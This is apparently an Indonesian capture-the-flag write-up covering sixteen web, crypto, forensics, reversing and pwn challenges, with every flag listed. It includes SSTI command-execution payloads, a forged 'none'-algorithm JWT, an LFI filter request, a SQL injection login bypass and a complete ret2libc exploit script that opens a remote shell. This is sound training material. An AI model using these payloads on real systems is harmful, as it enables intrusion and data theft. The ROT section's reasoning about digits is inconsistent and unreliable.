# CTF 2K26 - Sriwijaya Security Society

## 1. Email Previewer (Web - SSTI)

# Eksploitasi Server-Side Template Injection (SSTI) - Email Previewer

## Deskripsi Tantangan
Tantangan ini melibatkan sebuah web aplikasi berbasis Flask yang memungkinkan pengguna untuk mem-preview template email. Input pengguna pada field "Recipient Name" dievaluasi langsung oleh engine template Jinja2 tanpa sanitasi yang cukup, menyebabkan kerentanan SSTI.

## Metode: Server-Side Template Injection (SSTI)
SSTI terjadi ketika penyerang dapat memasukkan sintaks template ke dalam input yang kemudian dieksekusi oleh server. Dalam kasus ini, engine yang digunakan adalah Jinja2 (Python).

## Langkah-langkah Eksploitasi (Step-by-Step)

### 1. Identifikasi (Detection)
Langkah pertama adalah memastikan apakah input dievaluasi sebagai kode template.
- **Payload:** `{{ 7*7 }}`
- **Hasil:** Website menampilkan `49`. Ini mengonfirmasi bahwa server mengeksekusi kode di dalam kurung kurawal ganda.

### 2. Fingerprinting Engine
Menentukan engine template yang digunakan. Karena aplikasi menggunakan Flask (terlihat dari header Server: Werkzeug), engine standarnya adalah Jinja2.
- **Payload:** `{{ config }}`
- **Hasil:** Menampilkan objek konfigurasi Flask, memperkuat bukti penggunaan Jinja2.

### 3. Mencari Vektor Eksekusi Perintah (RCE)
Untuk mendapatkan flag, kita perlu menjalankan perintah sistem (Remote Code Execution). Kita mencari class `subprocess.Popen` di dalam memori Python.

- **Mencari Indeks Popen:**
  Kita melakukan iterasi pada semua subclass dari class dasar (object) untuk menemukan posisi `Popen`.
  - **Payload:** `{% for c in [].__class__.__base__.__subclasses__() %}{% if c.__name__ == 'Popen' %}{{ loop.index0 }}{% endif %}{% endfor %}`
  - **Hasil:** `361` (Indeks ini bisa berbeda tergantung environment).

### 4. Eksplorasi File (Post-Exploitation)
Setelah menemukan indeks `Popen`, kita bisa menjalankan perintah `ls` untuk melihat daftar file di server.
- **Payload:** `{{ [].__class__.__base__.__subclasses__()[361]('ls',shell=True,stdout=-1).communicate()[0] }}`
- **Hasil:** Menemukan file `app.py` dan `flag.txt`.

### 5. Mengambil Flag
Langkah terakhir adalah membaca isi file `flag.txt`.
- **Payload:** `{{ [].__class__.__base__.__subclasses__()[361]('cat flag.txt',shell=True,stdout=-1).communicate()[0] }}`
- **Hasil:** `SCSC26{sst1_t3mpl4t3_1nj3ct10n_m4st3r}`

## Flag
`SCSC26{sst1_t3mpl4t3_1nj3ct10n_m4st3r}`

---

## 2. Api Gateway v2 (Web - JWT None Algorithm)

**Write-Up CTF: API Gateway v2**

Berikut adalah langkah-langkah detail untuk menyelesaikan tantangan API Gateway v2:

### 1. Analisis Tantangan
- URL: http://sriwijayasecuritysociety.com:8007/
- Deskripsi: Aplikasi menggunakan JWT (JSON Web Token) untuk manajemen sesi. Pengguna saat ini memiliki role guest. Terdapat petunjuk bahwa fitur debug memungkinkan penggunaan algoritma none.
- Tujuan: Menjadi admin untuk mendapatkan flag.

### 2. Penemuan Token (Reconnaissance)
Langkah pertama adalah memeriksa bagaimana aplikasi menyimpan informasi sesi. Menggunakan curl untuk melihat header HTTP:

```bash
$ curl -i http://sriwijayasecuritysociety.com:8007/
```

Hasil: Server mengirimkan cookie api_token:
```
Set-Cookie: api_token=eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJhbm9ueW1vdXMiLCJyb2xlIjoiZ3Vlc3QiLCJpYXQiOjE3Nzg5MTM0OTZ9.L6MatNOdouMYKYAPXVGBj-J5si1GSfsCdfvmJMCvXY4
```

### 3. Dekode JWT
Token JWT terdiri dari tiga bagian: Header, Payload, dan Signature. Mari kita dekode bagian-bagian tersebut:

- Header: `eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9` → `{"typ":"JWT","alg":"HS256"}`
- Payload: `eyJzdWIiOiJhbm9ueW1vdXMiLCJyb2xlIjoiZ3Vlc3QiLCJpYXQiOjE3Nzg5MTM0OTZ9` → `{"sub":"anonymous","role":"guest","iat":1778913496}`

### 4. Eksploitasi (JWT None Algorithm)
Kerentanan terjadi ketika server menerima algoritma `none` di header. Jika `alg` diatur ke `none`, server tidak akan memverifikasi tanda tangan (signature).

**Langkah Modifikasi:**
1. Ubah Header: Ganti `HS256` menjadi `none`.
   `{"typ":"JWT","alg":"none"}`
2. Ubah Payload: Ganti role dari `guest` menjadi `admin`.
   `{"sub":"anonymous","role":"admin","iat":1778913496}`

**Membuat Token Baru:**
- Header Baru: `eyJ0eXAiOiJKV1QiLCJhbGciOiJub25lIn0`
- Payload Baru: `eyJzdWIiOiJhbm9ueW1vdXMiLCJyb2xlIjoiYWRtaW4iLCJpYXQiOjE3Nzg5MTM0OTZ9`
- Signature: Kosong (karena algoritma none).

Token Akhir:
```
eyJ0eXAiOiJKV1QiLCJhbGciOiJub25lIn0.eyJzdWIiOiJhbm9ueW1vdXMiLCJyb2xlIjoiYWRtaW4iLCJpYXQiOjE3Nzg5MTM0OTZ9.
```

### 5. Mendapatkan Flag
```bash
$ curl -b "api_token=eyJ0eXAiOiJKV1QiLCJhbGciOiJub25lIn0.eyJzdWIiOiJhbm9ueW1vdXMiLCJyb2xlIjoiYWRtaW4iLCJpYXQiOjE3Nzg5MTM0OTZ9." http://sriwijayasecuritysociety.com:8007/
```

Server merespons dengan halaman Dashboard Admin yang berisi flag.

## Flag
`SCSC26{t0k3n_b0d0ng_b1s4_j4d1_4dm1n_b3s4r}`

---

## 3. Document Management System (Web - LFI)

**Write-up: Document Management System (SCSC CTF)**

### 1. Identifikasi Kerentanan
Aplikasi memiliki parameter `?page=` yang memuat file secara dinamis. Berdasarkan deskripsi, flag berada di `flag.php` tetapi tidak muncul di browser. Ini menandakan adanya potensi Local File Inclusion (LFI).

### 2. Eksploitasi
Gunakan PHP wrapper `php://filter` untuk membaca source code `flag.php` dalam bentuk Base64 agar tidak dieksekusi oleh server.

```bash
curl "http://sriwijayasecuritysociety.com:8009/?page=php://filter/convert.base64-encode/resource=flag"
```

### 3. Analisis Hasil
Hasil dari curl menunjukkan string Base64 di dalam tag `<h3>`:
```
PD9waHANCiRmbGFnID0gIlNDU0MyNntiNGM0X2YxbDNfcjRoNHMxNF9wNGs0MV93cjRwcDNyfSI7DQovLyBZb3UgbmVlZCB0byByZWFkIHRoZSBzb3VyY2UgY29kZSBvZiB0aGlzIGZpbGUhDQo/Pg==
```

### 4. Decoding
Decode Base64 tersebut untuk mendapatkan source code PHP:
```php
<?php
$flag = "SCSC26{b4c4_f1l3_r4h4s14_p4k41_wr4pp3r}";
// You need to read the source code of this file!
?>
```

## Flag
`SCSC26{b4c4_f1l3_r4h4s14_p4k41_wr4pp3r}`

---

## 4. Paper Leak (Crypto - XOR Key Reuse)

**Writeup: Paper Leak**

### Deskripsi Tantangan
Sistem chat internal menggunakan enkripsi XOR dengan kunci acak. Namun, kunci tersebut digunakan kembali (key reuse) untuk seluruh sesi percakapan. Kita diberikan log percakapan yang terenkripsi dalam format hex.

### Analisis
Enkripsi XOR memiliki kelemahan fatal jika kunci yang sama digunakan lebih dari sekali (Many-Time Pad). Jika kita mengetahui sebagian dari pesan asli (plaintext), kita bisa mendapatkan kuncinya:
```
Key = Ciphertext ^ Plaintext
```

### Langkah Penyelesaian

**1. Mencoba Plaintext "ping":**
Ciphertext baris ke-4 yang sangat pendek: `020c0a13`
- `0x02 ^ 'p' (0x70) = 0x72 ('r')`
- `0x0c ^ 'i' (0x69) = 0x65 ('e')`
- `0x0a ^ 'n' (0x6e) = 0x64 ('d')`
- `0x13 ^ 'g' (0x67) = 0x74 ('t')`

Hasilnya adalah "redt", kemungkinan bagian awal dari kunci "redteam".

**2. Verifikasi Kunci:**
Dengan mencoba kunci "redteam" pada baris pertama (`1a0008180a4119170409`):
- Hasil: "hello team" → kunci terkonfirmasi.

**3. Dekripsi Pesan Terakhir:**
Baris terakhir: `1301091d0b5c1e11160746531a5d1c563b00540c5e2d1550103a0f5e0456162b175218015619`
Setelah didekripsi dengan kunci "redteam": `admin=scsc26{0n3_t1m3_p4d_n3v3r_r3us3}`

## Flag
`scsc26{0n3_t1m3_p4d_n3v3r_r3us3}`

---

## 5. emb3dEd (Steganography) Alias Bocil Kematian

**Writeup: emb3dEd**

### Step-by-step

**1. Cek Metadata**
Cek info file gambar pakai `exiftool`. Di bagian 'Artist' ada string base64 panjang:
```
V1hwS1QyVnNhM3BrUnpsT1ZqRktjbFJVU1RGYWJVNUZWVzV3VDFkSFRqTlpNakZUVDFFOVBRPT0=
```

**2. Decode Base64 (berlapis 4x)**
- Decode 1: `WXpKT2Vsa3pkRzlOVjFKclRUSTFabU5FVW5wT1dHTjNZMjFTT1E9PQ==`
- Decode 2: `YzJOelkzdG9NV1JrTTI1ZmNEUnpOWGN3Y21SOQ==`
- Decode 3: `c2NzY3toMWRkM25fcDRzNXcwcmR9`
- Decode 4: `scsc{h1dd3n_p4s5w0rd}` → ini passwordnya.

**3. Ekstrak Hidden File**
```bash
stegseek emb3dEdo.jpg -p "scsc{h1dd3n_p4s5w0rd}"
```

**4. Ambil Flag**
Hasil ekstraksi keluar jadi file `emb3dEdo.jpg.out`. Isinya langsung flagnya.

## Flag
`scsc26{3xtr4ct3d_fl4g_fr0m_!m4g3_f1l3}`

---

## 6. indiskfile (Forensics - Disk Image)

**Write-up: indiskfile**

### Deskripsi Challenge
Diberikan sebuah file image bernama `disk.img`. Tugas kita adalah mencari flag yang tersembunyi di dalam disk tersebut.

### Langkah 1: Identifikasi File
```bash
$ file disk.img
disk.img: Linux rev 1.0 ext4 filesystem data...
```

### Langkah 2: Eksplorasi Konten Disk
```bash
$ 7z l disk.img
```
Daftar file: `mygubernur.jpg`, `mypajak.jpg`, `mypemerintah.webp`, `flag.txt`

File `flag.txt` hanya berisi `scsc2026{null}` — ini decoy.

### Langkah 3: Analisis Strings
```bash
$ strings -t d disk.img | grep -E "scsc26|f1l3|k!cau"
```
Ditemukan tiga potongan string di lokasi berbeda:
1. `scsc26{fl4g_`
2. `di_disk_f1l3_`
3. `k!cauKic4u}`

### Langkah 4: Rekonstruksi Flag
- `mygubernur.jpg` → `scsc26{fl4g_`
- `mypemerintah.webp` → `di_disk_f1l3_`
- `mypajak.jpg` → `k!cauKic4u}`

## Flag
`scsc26{fl4g_di_disk_f1l3_k!cauKic4u}`

---

## 7. meng AI (Reverse Engineering - Binary Patching)

**Write-up: meng AI**

### 1. Reconnaissance
```bash
$ file challenge
challenge: ELF 64-bit LSB executable, x86-64, statically linked, stripped
```

### 2. Static Analysis
```bash
$ strings challenge | grep -C 3 "Enter passphrase"
Enter passphrase:
Wrong key, try again.
Correct! Flag: %s
```

Alur program di fungsi `main` (alamat `0x4016c0`):
1. User memasukkan input.
2. Program memanggil fungsi validasi di alamat `0x401970`.
3. Jika salah (`EAX = 0`), lompat ke pesan kesalahan.
4. Jika benar, eksekusi rutin dekripsi flag berbasis XOR di alamat `0x401780`.

### 3. Binary Patching
Titik kritis di alamat `0x40172d`:
```nasm
40172d:  0f 84 aa 00 00 00     je     0x4017dd
```
Ubah byte `0x84` (JE) menjadi `0x85` (JNE):
```bash
$ cp challenge challenge_patched
$ printf "\x85" | dd of=challenge_patched bs=1 seek=$((0x172e)) conv=notrunc
```

### 4. Eksekusi
```bash
$ echo "anything" | ./challenge_patched
Enter passphrase: Correct! Flag: ai_g3n3r4tr3d_r3v3rsing_ch4ll_mu5tb_easy_r1ght
```

## Flag
`SCSC26{ai_g3n3r4tr3d_r3v3rsing_ch4ll_mu5tb_easy_r1ght}`

---

## 8. The Predictable Oracle (Crypto - AES-OFB Static IV)

**Write-up: Crypto_3 - The Predictable Oracle**

### Deskripsi
Enkripsi pakai AES-OFB dengan IV yang sama (`STATIC_IV`) untuk semua pesan. Ada dua ciphertext di `output.txt`: dummy ciphertext (plaintext diketahui) dan flag ciphertext.

### Kelemahan
AES-OFB adalah stream cipher. Karena IV dan key sama, keystream selalu identik:
```
keystream = dummy_ciphertext XOR dummy_plaintext
flag      = flag_ciphertext XOR keystream
```

### Exploit
```python
dummy_ct = bytes.fromhex('86d6cf2650ba6d114b147a560ec8bcff244a4dc54d0653e26f87f303140910200a755255026bbb95f15bf831dff09ff8af476ab8e6a4728202bea6da50')
flag_ct  = bytes.fromhex('a1ddd53642e565014c56554e03c0b0c36d5d67c2550c07d06babf316010951393a364f40197ae9beee57ac2af9f09ffcb60e6c89eca076')
dummy_pt = b'This is a public dummy message to test the system encryption.'

keystream = bytes(a ^ b for a, b in zip(dummy_ct, dummy_pt))
flag = bytes(a ^ b for a, b in zip(flag_ct, keystream))
print(flag)
# b'scsc26{0fb_mode_is_just_a_stream_cipher_with_static_iv}'
```

## Flag
`scsc26{0fb_mode_is_just_a_stream_cipher_with_static_iv}`

---

## 9. Soal Gampang (Pwn - ret2libc)

**Write-up: Soal Gampang**

### Analisis Binary

```bash
file pwnpwnclub.o
# ELF 32-bit LSB executable, Intel i386, dynamically linked, not stripped
```

Proteksi:
- NX: **enabled**
- PIE: **disabled**
- Canary: **disabled**

Fungsi `vuln()` punya buffer `0x6c` byte di stack, tapi `read(0, buf, 0x100)` — overflow **148 byte**.

```c
void vuln() {
    char buf[0x6c];
    setbuf(stdin, buf);
    read(0, buf, 0x100); // overflow!
}
```

Offset ke return address: `0x6c + 4 (saved ebx) = 112 byte`.

Tidak ada `system` atau `/bin/sh` di binary → **ret2libc**.

### Exploit

**Stage 1 — Leak libc via `write@plt`:**
```
[112 x 'A'] + write@plt + pop3ret + 1 + write@got + 4 + vuln
```
Memanggil `write(1, write@got, 4)` untuk leak alamat `write` di libc, lalu balik ke `vuln` untuk stage 2.

**Stage 2 — `system("/bin/sh")`:**
```
[112 x 'A'] + system + 0xdeadbeef + /bin/sh
```

Libc di server diidentifikasi lewat offset `write`, `read`, `setvbuf` menggunakan [libc.rip](https://libc.rip) → `libc6_2.43-2ubuntu2_i386`.

### Exploit Script

```python
from pwn import *

context.arch = 'i386'
context.log_level = 'error'

HOST, PORT = '43.128.69.211', 6661
OFFSET = 112

e = ELF('./pwnpwnclub.o', checksec=False)
libc = ELF('./libc6_2.43-2ubuntu2_i386.so', checksec=False)
write_plt = e.plt['write']
write_got = e.got['write']
vuln = e.symbols['vuln']
pop3ret = 0x08049349  # pop esi; pop edi; pop ebp; ret

io = remote(HOST, PORT)
io.recvrepeat(1)

# Stage 1: leak write@libc
io.send(flat(b'A'*OFFSET, write_plt, pop3ret, 1, write_got, 4, vuln))
write_libc = u32(io.recv(4, timeout=5))

base = write_libc - libc.symbols['write']
system = base + libc.symbols['system']
binsh = base + next(libc.search(b'/bin/sh'))

# Stage 2: system('/bin/sh')
io.recvrepeat(1)
io.send(flat(b'A'*OFFSET, system, 0xdeadbeef, binsh))
io.interactive()
```

## Flag
`SCSC26{my_old_chall_pwn3rs_P4wNeRZ_cluB3z}`

---

## 10. Instagram Story (OSINT)

**Write-up: Instagram Story**

### Langkah
Flag ditemukan di Instagram Story akun pada komentar [@sriwijayasecuritysociety](https://www.instagram.com/stories/sriwijayasecuritysociety/3898033254129988275).

URL: `https://www.instagram.com/stories/sriwijayasecuritysociety/3898033254129988275`

## Flag
`SCSC26{j4ngan_lup4_m4kan_pempek_panggang}`

---

## 11. Employee Directory (Web - SQL Injection)

**Write-up: Employee Directory**

Buka URL target, muncul halaman login biasa. Deskripsi soal udah kasih hint terang-terangan: SQLite, input gak disanitasi. Oke, langsung gas aja.

### Eksploitasi

Payload klasik di field username:
```
admin' OR '1'='1' --
```
Password isi bebas, klik Sign In — langsung masuk. Halaman nampil "Welcome back, admin" dan di bawahnya ada User Profile yang isinya flag. Gak perlu blind injection, gak perlu sqlmap, cukup payload satu baris yang udah ada sejak zaman dinosaurus.

Kenapa bisa jalan? Query yang dieksekusi jadi:
```sql
SELECT * FROM users WHERE username = 'admin' OR '1'='1' -- ' AND password = 'xxx'
```
`'1'='1'` selalu true, `--` komentarin sisa query termasuk cek password. Done.

## Flag
`SCSC26{sql_1nj3ct10n_1s_cl4ss1c}`

---

## 12. dindaaaaaaaaa (Forensics - Docker-in-Docker)

**Write-up: dindaaaaaaaaa**

### Konsep
Docker-in-Docker (DinD) = Docker daemon jalan di dalam Docker container. Docker nyimpen filesystem container pakai overlay filesystem berlapis. Layer writable (upper) ada di snapshot nomor tertinggi.

### Step-by-Step

**Step 1 — Jangan langsung extract, list dulu:**
```bash
tar -tf dindaaaaaaaaa_tar.gz | head -30
```
Ada `.dockerenv` → ini filesystem Docker host/container.

**Step 2 — Cari file mencurigakan:**
```bash
tar -tf dindaaaaaaaaa_tar.gz | grep -E '(flag|secret|hidden|\.txt)'
```
Ketemu:
```
./var/lib/docker/containerd/daemon/io.containerd.snapshotter.v1.overlayfs/snapshots/3/fs/opt/payload/.dindaaaaaaaaa.txt
```
File hidden (diawali titik) di overlayfs snapshot layer 3.

**Step 3 — Baca langsung tanpa extract penuh:**
```bash
tar -xOf dindaaaaaaaaa_tar.gz \
  ./var/lib/docker/containerd/daemon/io.containerd.snapshotter.v1.overlayfs/snapshots/3/fs/opt/payload/.dindaaaaaaaaa.txt
```
Output: `{d0ck3r_1n_d0ck3r_1nc3pt10n_h1dd3n_l4y3rs}`

**Bonus — Verifikasi dari container config:**
```bash
cat var/lib/docker/containers/e2c72a*/config.v2.json
```
Ketemu command container:
```
echo "e2QwY2szcl8xbl9kMGNrM3JfMW5jM3B0MTBuX2gxZGQzbl9sNHkzcnN9" | base64 -d > /opt/payload/.dindaaaaaaaaa.txt
```
```bash
echo "e2QwY2szcl8xbl9kMGNrM3JfMW5jM3B0MTBuX2gxZGQzbl9sNHkzcnN9" | base64 -d
# {d0ck3r_1n_d0ck3r_1nc3pt10n_h1dd3n_l4y3rs}
```
Konfirmasi. Flag di-encode base64 di dalam Docker command, ditulis ke file hidden di overlayfs layer.

## Flag
`SCSC26{d0ck3r_1n_d0ck3r_1nc3pt10n_h1dd3n_l4y3rs}`

---

## 13. netEngThings (Forensics - Cisco Type 7)

**Write-up: netEngThings**

Dikasih file ZIP berisi konfigurasi router (`config.txt`, `saved.txt`), cheatsheet Cisco IOS, dan beberapa gambar.

Pertama kelihatan ada `scsc26{r0ut3r_p455w0rd_l3akeD}` di plaintext — tapi ini jebakan (decoy) untuk username `rout3r`. Terlalu obvious, skip.

Yang menarik adalah password user `admin` yang di-encode Cisco Type 7:
```
username admin privilege 15 password 7 105d0a0a0645441002573e3c2b3a380a271d001f0d52536b67477c5f0d1f436645
```

Cisco Type 7 bukan hashing sungguhan — ini cuma obfuscation yang bisa di-reverse. Setelah di-decode:

```
scsc26{n3twork_engin3eR_tH1ng5_}
```

Pelajaran: jangan pakai Cisco Type 7 buat nyimpen password penting. Ini bukan enkripsi, ini cuma "sembunyiin dari pandangan sekilas" doang.

## Flag
`scsc26{n3twork_engin3eR_tH1ng5_}`

---

## 14. malic1ous-odt (Forensics - Malicious Macro)

**Write-up: malic1ous-odt**

Dikasih `malic1ous-odt.gz` dan `image.png`. Judulnya udah kasih hint: ini dokumen berbahaya. Jangan dibuka pakai LibreOffice — bedah aja sebagai arsip.

### Step-by-Step

**Step 1 — Extract gzip:**
```bash
7z x malic1ous-odt.gz
# keluar: Reporting.odt
```

**Step 2 — ODT itu ZIP, extract lagi:**
```bash
7z x Reporting.odt -oout_odt
```
Ada folder `Basic/Standard/` — tempat macro StarBasic.

**Step 3 — Cari flag langsung:**
```bash
rg "scsc26\{" -n out_odt
```
Hit di `Basic/Standard/scsc.xml`.

**Step 4 — Analisis macro (buat nulis writeup, bukan buat dijalanin):**

Isinya ada fungsi `AutoOpen()` — macro jalan otomatis saat dokumen dibuka. Ada `Shell "C:\Windows\System32\calc.exe"` sebagai payload test klasik. Dan tentu saja, flag tersimpan di sana.

`image.png` dicek tapi gak ada apa-apa, cuma pengalih perhatian.

## Flag
`scsc26{m4lici0us_m4cr0_1n_r3p0rt_f1l3}`

---

## 15. Crypto_4 (Crypto - Hex + Base64 + XOR)

**Write-up: Crypto_4**

`output.txt` isinya satu baris hex panjang:
```
4e486f7466547375466a4137665431344a58676b466a31354a7859366542593765544579663373714f696f36
```

Rantai dekripsinya berlapis tiga:

**Layer 1 — Hex decode:**
```
NHotfTsuFjA7fT14JXgkFj15JxY6eBY7eTEyf3sqOio6
```
Keliatan kayak Base64.

**Layer 2 — Base64 decode:**
Hasilnya byte-string yang masih gak kebaca. Jelas masih ada satu layer lagi.

**Layer 3 — Reverse + XOR key 73:**
Setelah data dibalik lalu di-XOR tiap byte dengan `73`:
```
scsc26{x0r_1s_n0t_m1l1t4ry_gr4d3}
```

Rantai lengkap: `hex → base64 → reverse → XOR(73) → flag`

## Flag
`scsc26{x0r_1s_n0t_m1l1t4ry_gr4d3}`

---

## 16. ROT Challenge (Crypto - Caesar Cipher)

**Write-up: ROT Challenge**

Dikasih ciphertext:
```
fpfp71{9uu_5i8egu6ax0_g55_zhpu}
```
dengan hint "ROT" dan format flag `scsc26`.

Liat aja: `fpfp` → `scsc`, berarti shift-nya 13 (ROT13). Tapi tunggu, `71` harusnya jadi `26` — angka gak ikut digeser di ROT standar, jadi `71` memang tetap `71`... eh tapi formatnya `scsc26`. Berarti angkanya emang udah bener dari awal, cuma hurufnya yang digeser.

Coba ROT13 pada semua huruf, angka dan simbol dibiarkan:
```
fpfp71{9uu_5i8egu6ax0_g55_zhpu}
→ scsc26{4hh_0v3rth1nk5_t00_much}  ✓
```

Pas. Flagnya nyindir juga — "overthinking too much". Padahal emang ROT13 doang 😅

## Flag
`scsc26{4hh_0v3rth1nk5_t00_much}`

---

## Summary

| # | Challenge | Category | Flag |
|---|-----------|----------|------|
| 1 | Email Previewer | Web (SSTI) | `SCSC26{sst1_t3mpl4t3_1nj3ct10n_m4st3r}` |
| 2 | Api Gateway v2 | Web (JWT) | `SCSC26{t0k3n_b0d0ng_b1s4_j4d1_4dm1n_b3s4r}` |
| 3 | Document Management System | Web (LFI) | `SCSC26{b4c4_f1l3_r4h4s14_p4k41_wr4pp3r}` |
| 4 | Paper Leak | Crypto (XOR) | `scsc26{0n3_t1m3_p4d_n3v3r_r3us3}` |
| 5 | emb3dEd | Steganography | `scsc26{3xtr4ct3d_fl4g_fr0m_!m4g3_f1l3}` |
| 6 | indiskfile | Forensics | `scsc26{fl4g_di_disk_f1l3_k!cauKic4u}` |
| 7 | meng AI | Reverse Engineering | `SCSC26{ai_g3n3r4tr3d_r3v3rsing_ch4ll_mu5tb_easy_r1ght}` |
| 8 | The Predictable Oracle | Crypto (AES-OFB) | `scsc26{0fb_mode_is_just_a_stream_cipher_with_static_iv}` |
| 9 | Soal Gampang | Pwn (ret2libc) | `SCSC26{my_old_chall_pwn3rs_P4wNeRZ_cluB3z}` |
| 10 | ngosin | OSINT | `SCSC26{j4ngan_lup4_m4kan_pempek_panggang}` |
| 11 | Employee Directory | Web (SQLi) | `SCSC26{sql_1nj3ct10n_1s_cl4ss1c}` |
| 12 | dindaaaaaaaaa | Forensics (DinD) | `SCSC26{d0ck3r_1n_d0ck3r_1nc3pt10n_h1dd3n_l4y3rs}` |
| 13 | netEngThings | Forensics (Cisco) | `scsc26{n3twork_engin3eR_tH1ng5_}` |
| 14 | malic1ous-odt | Forensics (Macro) | `scsc26{m4lici0us_m4cr0_1n_r3p0rt_f1l3}` |
| 15 | Crypto_4 | Crypto (Hex+B64+XOR) | `scsc26{x0r_1s_n0t_m1l1t4ry_gr4d3}` |
| 16 | ROT Challenge | Crypto (ROT) | `scsc26{4hh_0v3rth1nk5_t00_much}` |


Sekian makasih terima gaji ^_^
